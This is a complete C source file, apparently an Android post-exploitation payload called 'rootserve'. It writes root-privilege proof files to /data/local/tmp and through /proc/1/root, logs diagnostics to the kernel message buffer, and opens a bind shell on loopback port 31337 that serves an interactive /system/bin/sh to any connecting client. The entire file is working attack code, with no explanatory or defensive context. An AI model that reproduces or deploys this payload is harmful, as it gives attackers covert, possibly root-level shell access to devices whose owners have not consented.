#define _GNU_SOURCE
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <fcntl.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <errno.h>

static void write_diag(const char *tag, int err) {
    char b[240];
    int n = snprintf(b, sizeof(b), "rootserve %s errno=%d uid=%d euid=%d pid=%d\n",
                     tag, err, getuid(), geteuid(), getpid());
    static const char *paths[] = {
        "/data/local/tmp/rootserve_diag",
        "/proc/1/root/data/local/tmp/rootserve_diag",
        "/dev/kmsg",
    };
    for (unsigned i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        int fd = open(paths[i], O_CREAT | O_WRONLY | O_APPEND, 0666);
        if (fd >= 0) {
            write(fd, b, n);
            close(fd);
        }
    }
}

static void proof(const char *path) {
    int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, 0666);
    if (fd >= 0) {
        char b[160];
        int n = snprintf(b, sizeof(b), "uid=%d euid=%d gid=%d egid=%d pid=%d\n",
                         getuid(), geteuid(), getgid(), getegid(), getpid());
        write(fd, b, n);
        close(fd);
        chmod(path, 0666);
    }
}

int main(void) {
    write_diag("start", 0);
    proof("/data/local/tmp/wq_root_proof");
    proof("/proc/1/root/data/local/tmp/wq_root_proof");
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) { int e = errno; write_diag("socket", e); return 64 + (e & 31); }
    int one = 1;
    setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    a.sin_port = htons(31337);
    if (bind(s, (struct sockaddr *)&a, sizeof(a)) != 0) {
        int e = errno; write_diag("bind", e); return 96 + (e & 31);
    }
    if (listen(s, 4) != 0) {
        int e = errno; write_diag("listen", e); return 128 + (e & 31);
    }
    write_diag("listening", 0);
    for (;;) {
        int c = accept(s, NULL, NULL);
        if (c < 0) {
            if (errno == EINTR) continue;
            break;
        }
        if (fork() == 0) {
            dup2(c, 0);
            dup2(c, 1);
            dup2(c, 2);
            close(c);
            execl("/system/bin/sh", "sh", "-i", NULL);
            _exit(127);
        }
        close(c);
    }
    return 4;
}
